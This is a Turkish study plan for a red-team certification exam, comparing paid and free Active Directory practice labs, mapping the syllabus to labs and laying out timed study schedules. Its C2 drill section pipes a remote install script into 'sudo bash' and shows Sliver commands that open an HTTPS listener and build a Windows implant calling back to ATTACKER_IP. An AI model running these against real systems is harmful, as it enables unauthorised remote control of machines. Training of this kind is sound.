# CRTeamer — Harici Lab Araştırması ve Çalışma Planı

| | |
|---|---|
| **Amaç** | Kendi lab kurulumunu beklemeden CRTeamer syllabus’ını kapsayan harici lablarla çalışmak |
| **Tarih** | 7 Aralık 2026 |
| **Durum** | Kendi lab duraklatıldı; harici lab/çalışma planı hazır |
| **İlgili dosyalar** | `00-lab-envanteri-ve-kurulum.md`, `01-lab-devam-durumu.md` |

> Fiyatlar ve erişim modelleri Aralık 2026 itibarıyla web kaynaklarından alınmıştır; satın alma öncesi resmi sayfadan doğrula. İndirimler dönemseldir.

---

## 1. Resmi CRTeamer Sınavı — Bilinenler

Resmi sayfa ve aday yorumlarından:

- **Süre:** 5 saat (diğer SecOps sınavları 4 saat; CRTeamer’a +1 saat).
- **Seviye:** Intermediate; en az ~2 yıl red team deneyimi öneriliyor.
- **Başlangıç:** Düşük yetkili domain kullanıcısı; dikey + yatay hareketle kritik sistemlere ilerleme.
- **Format:** Pratik, flag tabanlı; VPN ile bağlanılan canlı lab.
- **Geçme:** %60 pass, %75 merit.
- **AI:** Sınavda AI kullanımı yasak.
- **C2:** Araç sınırı yok; herhangi bir C2 kullanılabilir. Aday yorumuna göre sınav **out-of-the-box Kali** ile başlıyor; C2’yi sınav içinde kurman gerekiyor. Bu, zaman baskısının en büyük parçası.
- **Eğitim:** Resmi eğitim verilmiyor; bağımsız kaynaklar öneriliyor (ADSecurity, Harmj0y, TrustedSec, HackTricks, ired.team, SpecterOps, TryHackMe Red Team Labs, MITRE ATT&CK).
- **Fiyat:** Liste £250; dönemsel %90 indirimle £25 görülebiliyor (Black Friday kodu). Satın almadan önce doğrula.

**Çıkarım:** Sınav, “tek tek makine kırma” değil; düşük yetkili kullanıcıdan başlayıp **hızlı enumeration → privesc → credential → AD → DA → flag** zinciri istiyor. C2 kurulumu ve not alma hızı kritik.

---

## 2. Lab Seçenekleri — Karşılaştırma

### 2.1 Ücretsiz / kendi altyapın

| Lab | Ne sunuyor? | Zorluk | Kaynak | Link |
|---|---|---|---|---|
| **GOAD (Full)** | 5 VM, 2 forest, 3 domain; AD enum, Kerberos, ACL, lateral, persistence | Orta-ileri | Ücretsiz; Windows eval 180 gün | https://github.com/Orange-Cyberdefense/GOAD |
| **GOAD-Light** | 3 VM, 1 forest, 2 domain; daha az RAM | Orta | Ücretsiz | https://orange-cyberdefense.github.io/GOAD/labs/GOAD-Light/ |
| **MINILAB** | 2 VM (DC + workstation); temel AD | Başlangıç | Ücretsiz | https://orange-cyberdefense.github.io/GOAD/labs/MINILAB/ |
| **SCCM** | 4 VM; SCCM ile AD | İleri | Ücretsiz | https://orange-cyberdefense.github.io/GOAD/labs/SCCM/ |
| **Ludus** | Proxmox üzerinde otomatik AD/GOAD/ADCS range; WireGuard | Orta | Ücretsiz (kendi donanım) | https://docs.ludus.cloud/ |

**Artı:** Ücretsiz, tam kontrol, tekrar edilebilir; GOAD gerçekçi ACL/Kerberos/GPO yolları içerir.
**Eksi:** Kurulum/VM kaynağı gerekir; senin zaten yaşadığın “lab kurulumu” yorgunluğunu tekrar edebilir. GOAD-Light 3 VM ile sınırlı ama yine de kaynak ister.

### 2.2 Cloud / hazır lab — kurulum yok

| Platform / Lab | Kapsam | Zorluk | Erişim / fiyat | Link |
|---|---|---|---|---|
| **TryHackMe — Red Teaming path** | Red team fundamentals, AD, phishing, C2, privesc | Başlangıç-orta | Red Teaming path **MAX** ile; Premium’da kısmi; ücretsiz odalar var | https://tryhackme.com/path/outline/redteam |
| **HTB Pro Labs — Dante** | 16 makine; enum, exploit mod, lateral, local privesc | Başlangıç | HTB PRO $49/ay veya $490/yıl | https://www.hackthebox.com/hacker/pro-labs/red-team-operator-i |
| **HTB Pro Labs — P.O.O. / XEN / Hades** | Küçük AD ortamları; enum, lateral, privesc, pivot | Başlangıç-ileri | HTB PRO | aynı sayfa |
| **HTB Pro Labs — RastaLabs** | 15 makine; phishing/OSINT, AV/EDR, persistence, lateral, DA | Orta | HTB PRO | https://www.hackthebox.com/hacker/pro-labs/red-team-operator-ii |
| **HTB Pro Labs — Offshore / Cybernetics / APTLabs** | Büyük kurumsal simülasyonlar; ileri red team | İleri | HTB PRO | https://www.hackthebox.com/hacker/pro-labs |
| **Vulnlab (HTB’ye taşındı) — Ifrit** | 3 domain/forest; assumed breach; ADCS, relaying, zayıf AV | Kolay-orta | HTB Pro Labs kapsamında | https://www.vulnlab.com/main/red-team-labs |
| **Vulnlab — Wutai** | 4 domain/forest; credential phishing/spraying, PKI, ESXi, custom backdoor | Orta | HTB Pro Labs | aynı |
| **Vulnlab — Shinra** | 3 domain/forest; EDR, WDAC, AppLocker, CLM; delegation/relay, ADCS, MSSQL | Zor | HTB Pro Labs | aynı |
| **Vulnlab — Shiva** | Hybrid-AD + Azure; EDR/WDAC | Insane | HTB Pro Labs | aynı |

**Not:** HTB PRO (30 Eylül 2026’dan itibaren) $49/ay veya $490/yıl; VIP+ $25/ay veya $223/yıl. Vulnlab içeriği HTB Pro Labs’a dahil. TryHackMe Red Teaming path’i 29 Haziran 2026’dan sonra **MAX** planına taşındı; MAX ~$29-31/ay (yıllık ~$18-19/ay), Premium ~$10.50-17/ay.

### 2.3 Yapılandırılmış AD / red team eğitim labları

| Lab | Kapsam | Süre / fiyat | Neden CRTeamer’a uygun? | Link |
|---|---|---|---|---|
| **Altered Security CRTP (AD Lab)** | AD enum, trust, domain privesc, persistence, Kerberos (Golden/Silver), ACL, SQL trust, defense bypass; **Sliver C2 hazır VM** | 30 gün: $199 (sale) / $249; 60 gün $303/$379; 90 gün $399/$499; 1 sınav denemesi | Başlangıç dostu, kurs + lab + C2; CRTeamer’ın AD ve Kerberos bölümlerinin çoğunu kapsar | https://www.alteredsecurity.com/adlab |
| **Altered Security CRTE (Advanced Red Team Lab)** | Server 2025, Credential Guard, LAPS/gMSA/dMSA, ADCS, AD Sites, Azure hybrid, JEA, App Allowlisting, MDI/MDE; çok forest | 30 gün: $239/$299; 60 gün $399/$499; 90 gün $559/$699; 48 saat sınav | CRTeamer’ın ileri konuları (ADCS, delegation, JEA, persistence, hybrid) için en yakın ticari lab | https://www.alteredsecurity.com/redteamlab |
| **Altered Security ADCS Lab** | ADCS ESC aileleri | Ayrı lab | ADCS derinleşmesi | https://www.alteredsecurity.com/adcs |
| **Cyberwarfare Labs CRTA / CRTS** | Red team lab; initial access → privesc → AD → pivot; 30 gün | Ücretli | Alternatif yapılandırılmış lab | https://cyberwarfare.live/ |
| **OffSec PEN-300 (OSEP)** | Evasion, AD, lateral, payload | Pahalı; uzun | İleri seviye; CRTeamer’dan sonra | https://www.offsec.com/courses/pen-300/ |

---

## 3. Syllabus → Lab Eşlemesi

| Syllabus | En iyi lab(lar) |
|---|---|
| 1. Red Team Infrastructure & OPSEC | HTB RastaLabs, Vulnlab Wutai/Shinra, CRTP (C2), CRTE |
| 2. Payload Development & Execution | CRTP (Sliver), HTB RastaLabs, Vulnlab Shinra, CRTE |
| 3. Initial Access | Vulnlab Ifrit (assumed breach), Wutai (phishing), HTB RastaLabs, TryHackMe Red Team |
| 4. Local Enumeration | GOAD, HTB P.O.O./Dante, TryHackMe |
| 5. Windows PrivEsc | GOAD, HTB Dante/P.O.O., CRTP |
| 6. Credential Access & Replay | GOAD, CRTP, HTB RastaLabs, Vulnlab |
| 7. Lateral Movement | GOAD, HTB Dante/RastaLabs, Vulnlab |
| 8. AD Enumeration | GOAD, CRTP, BloodHound labs |
| 9. Kerberos | GOAD, CRTP, Vulnlab |
| 10. Domain PrivEsc | GOAD, CRTP, Vulnlab Ifrit/Wutai |
| 11. AD Persistence | CRTP, CRTE, GOAD |
| 12. LOTL / Native Binary | GOAD, HTB, Vulnlab Shinra (WDAC/AppLocker/CLM) |
| 13. PowerShell/.NET Tradecraft | CRTE (JEA/CLM/App Allowlisting), Vulnlab Shinra |
| 14. Offensive .NET / Tool Mod | CRTE, HTB RastaLabs, Vulnlab Shinra |
| 15. Privilege Maintenance | CRTE, GOAD, Vulnlab |

---

## 4. Önerilen Çalışma Planları

### Plan A — 4 hafta, dengeli (önerilen)

| Hafta | Odak | Lab / kaynak | Çıktı |
|---|---|---|---|
| 1 | AD temelleri + enumeration + Kerberoast/AS-REP + ACL | GOAD-Light (veya MINILAB) + TryHackMe AD odaları | Kendi notların: enum komutları, Kerberoast/AS-REP, ACL yolları |
| 2 | Yapılandırılmış AD + C2 | **CRTP lab** (30 gün) | Sliver ile C2 kurulumu, AD enum → DA zinciri |
| 3 | Privesc + credential + lateral + persistence | CRTP devam + GOAD | Hash/ticket/token, lateral, persistence notları |
| 4 | Sınav provası | HTB Pro Labs (Dante veya Vulnlab Ifrit) + 5 saatlik mock | 5 saatte C2’den flag’e; zayıf noktalar |

### Plan B — 10 gün, sınav yakınsa

| Gün | Odak |
|---|---|
| 1-2 | AD enum, BloodHound, Kerberoast/AS-REP, ACL (GOAD-Light/TryHackMe) |
| 3-4 | Windows privesc, SAM/LSASS/DPAPI, PTH/PTT |
| 5-6 | C2 kurulumu (Sliver/Havoc), payload, LNK/ISO/HTA, initial access |
| 7-8 | ADCS, delegation/RBCD, GPO abuse, LOTL, PowerShell/.NET |
| 9 | 5 saatlik timed mock (HTB/Vulnlab) |
| 10 | Review + cheatsheet + zayıf konular |

### Plan C — Minimum bütçe

- **GOAD-Light** (ücretsiz) + **TryHackMe ücretsiz odalar** (Red Team Recon, OPSEC, Fundamentals, Intro to Antivirus) + kendi labın.
- C2: **Sliver** (ücretsiz) veya **Havoc** (ücretsiz).
- Eksik: yapılandırılmış ADCS/delegation/JEA; bunları CRTE lab veya Vulnlab Shinra olmadan tam kapsamak zor.

---

## 5. C2 Kurulum Drili (sınav için kritik)

Sınav out-of-the-box Kali ile başlıyor; C2’yi sıfırdan kurman gerekiyor. Hedef: **30 dakikada** çalışan listener + payload.

**Sliver (ücretsiz):**
```bash
# Kali
curl https://sliver.sh/install | sudo bash
sliver-server
# server içinde:
https --lhost ATTACKER_IP --lport 443 --domain C2.DOMAIN.LOCAL
generate --https ATTACKER_IP:443 --os windows --arch amd64 --save /tmp/payload.exe
```
**Havoc (ücretsiz):** teamserver + profile; HTTPS listener, sleep/jitter.
**Mythic (ücretsiz):** Docker; agent + profile.

**Dril kontrol listesi:**
- [ ] Listener ayakta, Kali firewall’da port açık.
- [ ] Payload üretildi, Win11’de çalıştı, beacon geldi.
- [ ] `whoami`, `shell`, `upload/download`, `socks` çalışıyor.
- [ ] Yeni oturumda 5 dakikada tekrar kurabiliyorum.

---

## 6. Haftalık Rutin Önerisi

- 2 saat teori/not (HackTricks, ADSecurity, ired.team).
- 3 saat lab (GOAD/CRTP/HTB).
- 1 saat cheatsheet güncelleme (komut + çıktı + ekran görüntüsü).
- Haftada 1 kez **5 saatlik timed run** (sınav provası).
- Her lab sonunda: attack path diyagramı + kullanılan komutlar + tespit notu.

---

## 7. Ücretsiz Kaynaklar (resmi CRTeamer sayfasından + ek)

- ADSecurity — https://adsecurity.org/
- Harmj0y Blog — https://www.harmj0y.net/blog/
- TrustedSec — https://www.trustedsec.com/
- HackTricks — https://book.hacktricks.xyz/
- ired.team — https://www.ired.team/
- SpecterOps — https://posts.specterops.io/
- MITRE ATT&CK — https://attack.mitre.org/
- LOLBAS — https://lolbas-project.github.io/
- The Hacker Recipes — https://www.thehacker.recipes/
- PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings
- BloodHound docs — https://bloodhound.readthedocs.io/
- ADCS ESC reference — https://posts.specterops.io/certified-pre-owned-d95910965cd2

---

## 8. Kendi Labına Dönüş

Kendi labın tamamen çöpe gitmedi; `01-lab-devam-durumu.md` içinde tüm durum ve kaldığın yer var. Harici lablarda öğrendiklerini döndüğünde:

1. `helpdesk` parolasını düzelt.
2. Eksik ekran görüntülerini tamamla.
3. C2 + LNK/ISO initial access’i kur.
4. ADCS/delegation/JEA ile Faz 3’ü tamamla.
5. Portföy düzenini yap.

Ama şimdilik öncelik: **sınav teknikleri + hız**. Lab kurulumu değil.

---

## 9. Kaynaklar

- CRTeamer resmi sayfa: https://pentestingexams.com/certifications/professional/certified-red-teamer
- GOAD: https://github.com/Orange-Cyberdefense/GOAD
- GOAD dokümantasyon: https://orange-cyberdefense.github.io/GOAD/
- HTB Pro Labs: https://www.hackthebox.com/hacker/pro-labs
- HTB PRO duyurusu: https://www.hackthebox.com/blog/htb-pro-plan-announcement
- Vulnlab Red Team Labs: https://www.vulnlab.com/main/red-team-labs
- Vulnlab → HTB: https://roadmap.hackthebox.com/changelog/more-hands-on-practice-with-vulnlab-labs-coming-to-htb
- Altered Security CRTP: https://www.alteredsecurity.com/adlab
- Altered Security CRTE: https://www.alteredsecurity.com/redteamlab
- TryHackMe Red Team path: https://tryhackme.com/path/outline/redteam
- TryHackMe fiyatlandırma: https://tryhackme.com/resources/blog/cyber-security-training-subscriptions-compared-cost-features-roi-2026
- Ludus: https://docs.ludus.cloud/

---

*Son güncelleme: 7 Aralık 2026 — harici lab araştırması ve çalışma planı.*
